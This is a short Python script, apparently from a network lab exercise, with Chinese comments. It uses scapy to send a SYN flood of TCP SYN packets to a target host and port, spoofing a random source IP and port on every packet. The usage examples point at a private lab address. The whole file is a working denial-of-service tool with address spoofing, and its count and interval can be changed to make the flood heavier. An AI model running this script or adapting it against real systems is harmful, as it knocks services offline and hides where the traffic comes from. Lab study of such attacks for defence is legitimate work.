"""
SYN-Flood 发送端（hostA）
用法：
    sudo python A.py --dst 172.19.74.243
    sudo python A.py --dst 172.19.74.243 --dst-port 80 --count 100 --interval 0.01
"""

import argparse
import time

from scapy.layers.inet import IP, TCP
from scapy.sendrecv import send
from scapy.volatile import RandShort, RandIP


def main():
    parser = argparse.ArgumentParser(description="SYN-Flood 向 hostB 发送 TCP SYN 报文")
    parser.add_argument("--iface", default=None, help="发送接口（默认自动选择）")
    parser.add_argument("--dst", required=True, help="hostB 的 IP 地址")
    parser.add_argument("--dst-port", type=int, default=80, help="目的端口（默认 80）")
    parser.add_argument("--count", type=int, default=100, help="发送数量（默认 100）")
    parser.add_argument("--interval", type=float, default=0.01, help="发送间隔秒数（默认 0.01）")
    args = parser.parse_args()

    print(f"=== SYN Flood ===")
    print(f"  Target      : {args.dst}:{args.dst_port}")
    print(f"  Count       : {args.count}")
    print(f"  Interval    : {args.interval}s")
    print(f"{'=' * 40}")

    for i in range(args.count):
        src_ip = RandIP()          # 随机源 IP
        src_port = int(RandShort())  # 随机源端口
        pkt = IP(src=src_ip, dst=args.dst) / TCP(sport=src_port, dport=args.dst_port, flags="S")
        send(pkt, iface=args.iface, verbose=False)
        print(f"  [{i+1}/{args.count}] {src_ip}:{src_port} -> {args.dst}:{args.dst_port}  SYN")

        if i + 1 < args.count:
            time.sleep(args.interval)


if __name__ == "__main__":
    main()
